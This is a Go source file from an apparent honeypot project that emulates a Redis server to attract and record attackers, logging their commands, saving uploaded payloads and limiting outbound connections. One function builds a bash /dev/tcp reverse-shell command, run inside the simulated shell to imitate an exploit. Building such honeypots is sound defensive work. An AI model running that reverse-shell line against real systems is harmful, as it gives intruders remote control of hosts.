package main

import (
	"context"
	"errors"
	"fmt"
	"log"
	"net"
	"path"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/clock"
	"github.com/tstromberg/confuSSHion/pkg/fetch"
	"github.com/tstromberg/confuSSHion/pkg/holodeck"
	"github.com/tstromberg/confuSSHion/pkg/ingest"
	"github.com/tstromberg/confuSSHion/pkg/redis"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
	"k8s.io/klog/v2"
)

// Redis decoy limits.
const (
	maxRedisConns      = 128      // concurrent connections
	maxRedisTranscript = 64 << 10 // bytes of commands recorded per connection
)

// startRedisDecoy serves the active persona's Redis server, if it runs one,
// on port (or the systemd-passed listener ln). Connections while a persona
// without Redis is active are closed, as a closed port would.
//
// A REPLICAOF connects to the master through dialer, which reaches only
// public addresses; with a nil dialer, no master is reachable.
func startRedisDecoy(ctx context.Context, h *holodeck.Holodeck, dialer holodeck.Dialer, host string, port int, ln net.Listener) {
	if ln == nil && port <= 0 {
		return
	}
	if ln == nil {
		var err error
		if ln, err = (&net.ListenConfig{}).Listen(ctx, "tcp", net.JoinHostPort(host, strconv.Itoa(port))); err != nil {
			log.Printf("Redis decoy: %v", err)
			return
		}
	}
	log.Printf("Listening on %s for Redis decoy traffic (persona port %d)...", ln.Addr(), redis.Port)
	go func() {
		<-ctx.Done()
		_ = ln.Close() //nolint:errcheck // shutting down
	}()
	go func() {
		slots := make(chan struct{}, maxRedisConns)
		for {
			nc, err := ln.Accept()
			if err != nil {
				if errors.Is(err, net.ErrClosed) || ctx.Err() != nil {
					return
				}
				klog.Warningf("redis accept: %v", err)
				continue
			}
			select {
			case slots <- struct{}{}:
			default:
				klog.Warningf("redis connection from %s refused: %d connections open", nc.RemoteAddr(), maxRedisConns)
				_ = nc.Close() //nolint:errcheck // refusing
				continue
			}
			go func() {
				defer func() { <-slots }()
				serveRedis(ctx, h, dialer, nc)
			}()
		}
	}()
}

// serveRedis serves one connection as the active persona's Redis server.
func serveRedis(ctx context.Context, h *holodeck.Holodeck, dialer holodeck.Dialer, nc net.Conn) {
	var inst *redis.Instance
	if host, ok := h.Persona().(redis.Host); ok {
		inst = host.Redis()
	}
	if inst == nil {
		klog.Infof("redis connection from=%s closed: active persona runs no Redis", nc.RemoteAddr())
		_ = nc.Close() //nolint:errcheck // nothing listens here on this persona
		return
	}
	cc := &countingConn{Conn: nc}
	ctx = context.WithValue(ctx, clock.HoldKey{}, cc.hold)
	b := &redisBackend{
		ctx: ctx, h: h, dialer: dialer, user: inst.User, version: inst.Version, privileged: inst.Privileged(),
		remote: nc.RemoteAddr().String(), local: nc.LocalAddr().String(), started: time.Now().UTC(),
	}
	klog.Infof("redis connection from=%s local=%s", b.remote, b.local)
	inst.ServeConn(ctx, cc, b)
	b.flush(ctx, cc.rx.Load(), cc.tx.Load())
	klog.Infof("redis connection from=%s closed exchanges=%d", b.remote, b.exchanges)
}

// redisBackend connects a Redis decoy connection to the holodeck: files are
// read and written in the remote address's VFS overlay as the server's
// account, the code execution it gives a client (planted cron jobs, module
// commands) runs in the persona's shell, replication masters are reached
// through dialer, and all of it is recorded, in order, under one session.
type redisBackend struct {
	started   time.Time
	ctx       context.Context //nolint:containedctx // the connection's context
	h         *holodeck.Holodeck
	dialer    holodeck.Dialer
	ss        *holodeck.ServiceSession
	remote    string
	version   string
	user      string // the server's OS account
	local     string
	first     string // the first command not yet recorded
	pending   strings.Builder
	recorded  int // transcript bytes kept
	exchanges int
	mu        sync.Mutex
	// running is held while a command runs: a cron job and a module command
	// that fetch the same file would otherwise interleave their writes.
	running sync.Mutex
	// privileged is set when the server may write anywhere; otherwise a
	// SAVE needs write and search permission on its directory, as the
	// temporary file Redis renames into place does.
	privileged bool
}

func (b *redisBackend) session(first string) *holodeck.ServiceSession {
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.ss == nil {
		b.ss = b.h.StartServiceSession(b.ctx, &holodeck.ExecRequest{
			StartTime:     b.started,
			RemoteAddr:    b.remote,
			LocalAddr:     b.local,
			User:          b.user,
			AuthMethod:    "redis/default",
			ClientVersion: "redis " + b.version,
			LoginCommand:  truncateSQL(first),
			ExchangeKind:  "redis",
		})
	}
	return b.ss
}

func (b *redisBackend) WaitForCPU(ctx context.Context) {
	b.h.WaitForCPU(ctx, b.remote)
}

// Note adds a command or connection event and its outcome to the transcript.
func (b *redisBackend) Note(cmd, reply string) {
	// Quote a command name that could be mistaken for a reply prefix.
	if strings.HasPrefix(cmd, "-- ") {
		cmd = `"--"` + cmd[2:]
	}
	b.session(cmd)
	klog.V(1).Infof("redis from=%s cmd=%q reply=%q", b.remote, truncateSQL(cmd), truncateSQL(reply))
	b.mu.Lock()
	defer b.mu.Unlock()
	b.exchanges++
	if b.recorded >= maxRedisTranscript {
		return
	}
	if b.first == "" {
		b.first = truncateSQL(cmd)
	}
	n := b.pending.Len()
	b.pending.WriteString(cmd + "\n")
	for line := range strings.SplitSeq(reply, "\n") {
		b.pending.WriteString("-- " + line + "\n")
	}
	b.recorded += b.pending.Len() - n
}

// takePending returns and clears the transcript not yet recorded.
func (b *redisBackend) takePending() (input, transcript string) {
	b.mu.Lock()
	defer b.mu.Unlock()
	input, transcript = b.first, b.pending.String()
	b.first = ""
	b.pending.Reset()
	return input, transcript
}

// Run runs cmd in the persona's shell as the server's account, after
// recording the commands that led to it, and returns its output.
func (b *redisBackend) Run(origin, cmd string) string {
	b.running.Lock()
	defer b.running.Unlock()
	ss := b.sessionFlushed(cmd)
	klog.Infof("redis from=%s code execution origin=%q cmd=%q", b.remote, origin, truncateSQL(cmd))
	// The "rce" event marks the command as code execution the Redis server
	// gave the client, not one typed at a shell.
	ss.RecordEvent(b.ctx, "rce", origin, cmd, 0)
	ctx := b.ctx
	if strings.HasPrefix(origin, "redis cron job") { // which nobody waits for
		ctx, _ = clock.Detached(ctx)
	}
	res := ss.RunCommand(ctx, cmd, nil)
	ss.RecordEvent(b.ctx, "cmd", cmd, res.Stdout+res.Stderr, res.ExitCode)
	return res.Stdout + res.Stderr
}

// ReverseShell connects a non-interactive /bin/sh to host:port, as an
// exploit module's connect, dup2, and execve do, through bash's /dev/tcp,
// which the holodeck connects through the public-address guard. The redis
// package has checked host and port, so neither can break the quoting.
func (b *redisBackend) ReverseShell(origin, host, port string) {
	b.Run(origin, "bash -c '/bin/sh >& /dev/tcp/"+host+"/"+port+" 0>&1'")
}

// sessionFlushed returns the session after recording the transcript so far,
// so the event the caller records next follows the commands before it.
func (b *redisBackend) sessionFlushed(first string) *holodeck.ServiceSession {
	ss := b.session(first)
	b.recordPending(b.ctx, ss)
	return ss
}

// Payload keeps a value or script the client sent as a session sample,
// uploaded to Atomdrift, with the client as its source.
func (b *redisBackend) Payload(name string, data []byte) {
	host, _, err := net.SplitHostPort(b.remote)
	if err != nil {
		host = b.remote
	}
	if strings.Contains(host, ":") {
		host = "[" + host + "]"
	}
	b.sessionFlushed("PAYLOAD "+name).RecordPayload(b.ctx, name, "redis://"+host+"/"+name, "redis-payload", data)
}

// Dial connects to a replication master through the public-address guard.
// A master it may never reach wraps redis.ErrNoRoute, so the server stops
// trying.
func (b *redisBackend) Dial(ctx context.Context, address string) (net.Conn, error) {
	if b.dialer == nil {
		klog.Infof("redis from=%s replication master=%q not contacted: outbound connections are off", b.remote, address)
		return nil, fmt.Errorf("outbound connections are off: %w", redis.ErrNoRoute)
	}
	nc, err := b.dialer.DialTCP(ctx, address)
	if errors.Is(err, fetch.ErrForbidden) {
		return nil, fmt.Errorf("%w: %w", redis.ErrNoRoute, err)
	}
	return nc, err
}

// Upstream records what came of replicating from a master.
func (b *redisBackend) Upstream(url, outcome string) {
	klog.Infof("redis from=%s replication master=%q outcome=%q", b.remote, url, outcome)
	b.sessionFlushed("REPLICAOF "+url).RecordEvent(b.ctx, "redis-replicaof", url, outcome, 0)
}

func (b *redisBackend) flush(ctx context.Context, rx, tx int64) {
	b.mu.Lock()
	ss := b.ss
	b.mu.Unlock()
	if ss == nil {
		return
	}
	bg := context.WithoutCancel(ctx)
	b.recordPending(bg, ss)
	ss.Close(bg, rx, tx)
}

func (b *redisBackend) recordPending(ctx context.Context, ss *holodeck.ServiceSession) {
	if input, text := b.takePending(); text != "" {
		_, failures := ingest.RedisTranscriptCounts(text)
		exitCode := 0
		if failures > 0 {
			exitCode = 1
		}
		ss.RecordEvent(ctx, "redis", input, text, exitCode)
	}
}

func (b *redisBackend) ReadFile(p string) ([]byte, error) {
	return b.session("READ "+p).ReadFile(b.ctx, webapp.VFSPath(p), "redis-read "+p)
}

// WriteFile writes p in the overlay as the server's account. A source URL,
// such as a replication master's, becomes the sample's provenance.
func (b *redisBackend) WriteFile(p string, data []byte, source string) error {
	vp := webapp.VFSPath(p)
	fsys := b.h.OverlayFS(b.ctx, b.remote, b.user)
	if !b.privileged && fsys != nil {
		if err := fsys.Access(path.Dir(vp), 0o3); err != nil {
			klog.Infof("redis from=%s write to %q refused for %s: %v", b.remote, p, b.user, err)
			return err
		}
	}
	op := "redis-save "
	if source != "" {
		op = "redis-replica " + source + " "
		fsys.SetSourceURL(vp, source)
	}
	return b.session("SAVE "+p).WriteFile(b.ctx, vp, data, 0o644, op+p)
}

func (b *redisBackend) IsDir(p string) bool {
	_, err := b.h.ReadOverlayFile(b.ctx, b.remote, b.user, webapp.VFSPath(p))
	return errors.Is(err, vfs.ErrIsDir)
}

func (b *redisBackend) UserExists(name string) bool {
	if name == "" {
		return false
	}
	data, err := b.h.ReadOverlayFile(b.ctx, b.remote, b.user, "/etc/passwd")
	if err != nil {
		return name == "root"
	}
	prefix := name + ":"
	for line := range strings.Lines(string(data)) {
		if strings.HasPrefix(line, prefix) {
			return true
		}
	}
	return false
}
